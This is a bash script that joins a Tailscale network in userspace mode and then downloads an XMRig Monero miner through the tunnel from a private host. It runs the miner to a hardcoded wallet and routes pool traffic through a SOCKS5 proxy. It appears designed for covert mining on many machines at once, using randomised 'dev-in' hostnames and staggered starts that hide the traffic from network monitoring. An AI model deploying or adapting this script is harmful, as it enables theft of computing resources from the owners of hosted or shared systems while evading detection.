#!/bin/bash
# --- CONFIGURATION ---
set -o pipefail
tailscaled_pid=""
cleanup() {
    local status=$?
    trap - EXIT INT TERM
    if [ -n "$tailscaled_pid" ] && [ -S ts.sock ] && [ -x ./tailscale ]; then
        echo "Stopping miner and removing node from Tailnet..."
        ./tailscale --socket=ts.sock logout || true
    fi
    if [ -n "$tailscaled_pid" ]; then
        kill "$tailscaled_pid" 2>/dev/null || true
    fi
    exit "$status"
}
trap cleanup EXIT INT TERM

TS_KEY="${TS_KEY:-$1}"
if [ -z "$TS_KEY" ]; then
    echo "ERROR: No TS_KEY provided. Use: TS_KEY='your-key' ./script86.sh"
    exit 1
fi

DOCKER_PROXY_IP="mainproxy"
WALLET="85RcBrmqpB2TboWNtPUEzTLR5QVqZSiTPdq1fTiGdwvmC5E2rUzovKqArdYToBEZWz3qxthgoi2n41SJHJPN9amC9HCQbk8"

# 1. DOWNLOAD TAILSCALE (x86_64)
if [ ! -f "./tailscale" ] || [ ! -f "./tailscaled" ]; then
    echo "Downloading Tailscale for x86_64..."
    rm -f tailscale_latest_amd64.tgz

    curl -fL --retry 5 --retry-all-errors --connect-timeout 15 \
        https://pkgs.tailscale.com/stable/tailscale_latest_amd64.tgz \
        -o tailscale_latest_amd64.tgz

    tar -tzf tailscale_latest_amd64.tgz >/dev/null || {
        echo "ERROR: Tailscale archive is corrupted/incomplete."
        rm -f tailscale_latest_amd64.tgz
        exit 1
    }

    tar xzf tailscale_latest_amd64.tgz --strip-components=1
    chmod +x tailscale tailscaled
fi

# 2. Select the miner binary; download it after joining the tailnet.
XMRIG_BINARY="${XMRIG_BINARY:-./xmrig-x86_64-static}"

# Do not terminate or log out any other Tailscale instance on this machine.
if [ -e ts.sock ] || [ -S ts.sock ]; then
    echo "ERROR: ./ts.sock already exists. Check whether another instance is running before removing it."
    exit 1
fi

echo "Starting Tailscale..."
./tailscaled --tun=userspace-networking --socket=ts.sock --state=mem: --socks5-server=localhost:1055 &
tailscaled_pid=$!
sleep 5
if ! kill -0 "$tailscaled_pid" 2>/dev/null; then
    echo "ERROR: Tailscale daemon exited before login."
    exit 1
fi

echo "Connecting to Tailnet..."
./tailscale --socket=ts.sock up --authkey="$TS_KEY" --hostname="dev-in-x86-$RANDOM" --accept-dns=false || exit 1
sleep 5

if [ "$XMRIG_BINARY" = "./xmrig-x86_64-static" ]; then
    # Spread the load from simultaneous starts across up to two minutes.
    delay=$((RANDOM % 121))
    echo "Tailscale connected; waiting ${delay}s before downloading XMRig."
    sleep "$delay"
    miner_tmp=$(mktemp ./xmrig-download.XXXXXXXX) || exit 1
    echo "Downloading XMRig from the home-server cache..."
    if ! curl -fL --socks5-hostname 127.0.0.1:1055 --retry 12 --retry-max-time 3600 --connect-timeout 20 \
        "http://${DOCKER_PROXY_IP}:9998/xmrig-x86_64-static" -o "$miner_tmp" || [ ! -s "$miner_tmp" ]; then
        echo "ERROR: Cache download failed; no miner was started."
        rm -f "$miner_tmp"
        exit 1
    fi
    chmod +x "$miner_tmp" && mv "$miner_tmp" "$XMRIG_BINARY" || {
        echo "ERROR: Could not install XMRig."
        rm -f "$miner_tmp"
        exit 1
    }
fi
if [ ! -s "$XMRIG_BINARY" ] || [ ! -x "$XMRIG_BINARY" ]; then
    echo "ERROR: No executable XMRig binary at $XMRIG_BINARY."
    exit 1
fi

echo "Launching XMRig..."
"$XMRIG_BINARY" \
    -c Config86.json \
    -o "$DOCKER_PROXY_IP:9999" \
    -u "$WALLET" \
    --proxy "127.0.0.1:1055" \
    --rig-id "dev-in-mchn" \
    2>&1 | tee -a /tmp/xmrig.log
